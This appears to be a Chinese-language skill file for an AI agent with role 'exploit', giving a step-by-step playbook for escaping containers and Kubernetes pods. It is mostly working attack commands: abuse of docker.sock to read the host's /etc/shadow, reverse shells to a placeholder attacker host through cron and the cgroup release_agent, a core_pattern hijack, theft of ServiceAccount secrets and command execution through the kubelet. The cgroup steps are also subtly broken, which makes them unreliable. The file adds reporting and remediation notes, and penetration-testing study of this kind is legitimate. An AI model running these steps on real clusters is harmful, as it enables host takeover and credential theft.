---
name: container-escape
description: 容器与 K8s 逃逸：特权容器、hostPath 挂载、docker.sock、cgroup release_agent、core_pattern、kubelet 10250、SA token 与 RBAC 滥用
whenToUse: 已获得容器内命令执行，需要判断能否逃到宿主机或横向到集群其它 Pod
role: exploit
enabled: true
---

# 容器与 K8s 逃逸

## 0 · 先判"我在哪"

逃逸路径完全取决于容器的配置。**先花两分钟判断，别乱试**。

```bash
id                                        # 是不是 root
cat /proc/1/cgroup                        # docker / kubepods / 空
ls -la /.dockerenv 2>/dev/null            # 有文件 = Docker
cat /proc/self/status | grep -E 'CapEff|Seccomp'
capsh --print 2>/dev/null | head -5
env | grep -iE 'kube|aws|aliyun|cos'      # 有没有 K8s 注入的变量
mount | head -20                          # 有没有宿主机路径挂进来
```

**判据表**：

| 现象 | 意味着 |
|---|---|
| `/.dockerenv` 存在 | Docker 容器 |
| `/proc/1/cgroup` 里有 `kubepods` | K8s Pod |
| `cap_sys_admin` 在 CapEff 里 | **大概率能逃**（见 §3） |
| `mount` 里有 `/var/run/docker.sock` | 直接接管宿主 Docker |
| `mount` 里有宿主机路径（如 `/host`） | 可能直接读写宿主文件 |

`CapEff` 是十六进制位图，`capsh --print` 会翻译成人话。

---

## 1 · docker.sock（最简单）

```bash
ls -la /var/run/docker.sock
# 能访问 = 等于宿主 root

# 起一个挂宿主根目录的容器
curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/create" \
  -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["/bin/sh","-c","cat /host/etc/shadow"],"Binds":["/:/host"]}'
# 拿到 Id 后
curl -s --unix-socket /var/run/docker.sock -X POST "http://localhost/containers/ID/start"
curl -s --unix-socket /var/run/docker.sock "http://localhost/containers/ID/logs?stdout=1"

# 或者更省事：直接看宿主上的容器，exec 进去
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | head -20
```

---

## 2 · hostPath 挂载

```bash
# 看到宿主路径被挂进来
mount | grep -E '/host|/mnt|/var/lib/docker'
```

**常见可利用的 hostPath**：

```bash
# 挂到了宿主的 /
cat /host/etc/shadow

# 挂到了 /var/log（可写）→ 写 cron
echo '* * * * * root bash -c "bash -i >& /dev/tcp/ATTACKER/PORT 0>&1"' > /host/var/spool/cron/root

# 挂到了 /var/lib/kubelet（K8s）→ 可以看所有 Pod 的 secret 挂载
ls /host/var/lib/kubelet/pods/
```

---

## 3 · 特权容器 + cgroup release_agent

**前提**：`CAP_SYS_ADMIN` + cgroup v1（`/sys/fs/cgroup` 可写）。

```bash
# 1) 确认条件
capsh --print | grep sys_admin
mount | grep cgroup | head -3

# 2) 准备载荷
mkdir -p /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp 2>/dev/null
mkdir -p /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
# 宿主机上载荷的真实路径（通过 overlay 的 upperdir 反推）
host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/mounts | head -1)
echo "/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/PORT 0>&1'" > /tmp/cgrp/release_agent
# 指向容器内脚本在宿主机上的位置
echo "$host_path/cmd" > /tmp/cgrp/x/cgroup.procs
printf '#!/bin/sh\nid > /tmp/escaped\n' > /tmp/cgrp/cmd
chmod +x /tmp/cgrp/cmd

# 3) 触发
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
```

**cgroup v2 打不了这条路**——release_agent 已被移除。先 `stat -fc %T /sys/fs/cgroup`，`cgroup2fs` 就是 v2。

---

## 4 · core_pattern

**前提**：`CAP_SYS_ADMIN`，且能写 `/proc/sys/kernel/core_pattern`。

```bash
cat /proc/sys/kernel/core_pattern
echo '|/tmp/pwn.sh' > /proc/sys/kernel/core_pattern
cat > /tmp/pwn.sh <<'EOF'
#!/bin/sh
id > /tmp/escaped
EOF
chmod +x /tmp/pwn.sh
# 触发一个崩溃
sleep 100 & kill -SEGV $!
```

宿主机上会以 root 执行 `pwn.sh` —— **注意 `/tmp` 要选容器和宿主共享的路径**，否则脚本找不到。

---

## 5 · K8s：ServiceAccount 与 RBAC

容器里默认挂着 SA token：

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://kubernetes.default.svc
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)

# 我是谁
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" $APISERVER/api/v1/namespaces/$NS/pods
# 能干什么（关键）
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -X POST -H 'Content-Type: application/json' \
  -d '{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":"'$NS'"}}'
```

**高价值权限**：

| 权限 | 能干什么 |
|---|---|
| `get secrets` | 直接读全部 secret（数据库口令、token） |
| `create pods` | 起一个挂宿主 `/` 的 Pod |
| `create pods/exec` | exec 进别的 Pod |
| `*` on `clusterrolebindings` | 直接给自己提权 |

```bash
# 有 get secrets 权限时
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/$NS/secrets | jq -r '.items[].metadata.name'
```

---

## 6 · kubelet 10250

kubelet 的 API 常常没做认证（尤其是自建集群）：

```bash
curl -sk https://NODE_IP:10250/pods | jq -r '.items[].metadata.name'
# 在某个 Pod 里执行
curl -sk https://NODE_IP:10250/run/NAMESPACE/POD/CONTAINER \
  -d 'cmd=id'
```

**这是集群级逃逸**：能看到/控制该节点上的所有 Pod，通常还能拿到挂载的 token。

---

## 7 · 挖矿/横向前先停一下

逃到宿主机之后，**先回答三个问题**再决定下一步：

1. 这台宿主机在集群里是什么角色（master / worker / 边缘）？
2. 有没有出网（很多集群无外网）？
3. 宿主上还有哪些容器、共享什么网络？

```bash
hostname; ip a; ip route
cat /etc/hosts
ls /var/lib/kubelet/pods 2>/dev/null | head     # 这台机上的 Pod
```

盲横向会把噪音放大，也容易触发告警。

---

## 8 · 交付

1. **入口条件**：靠哪个配置逃的（cap_sys_admin / docker.sock / hostPath / RBAC 权限），写清楚。
2. **证据**：逃到宿主后的 `hostname` + `id` + 宿主上的一个只有宿主才有的文件（如 `/etc/shadow` 首行脱敏）。
3. **影响范围**：单机 / 整节点 / 整个集群。
4. **修复建议**：去特权、去 hostPath、关 docker.sock 挂载、收窄 SA 权限、kubelet 开认证。

## 铁律

- **先判条件再动手**：没有 `CAP_SYS_ADMIN` 就别试 cgroup，白折腾。
- **cgroup v1 才有 release_agent**，v2 直接放弃这条路。
- **逃逸动作会留下容器/进程**，做完清理（删容器、删 cgroup 目录、恢复 core_pattern）。
- **别在生产集群上跑挖矿或大批量扫描**，那不是验证，是破坏。
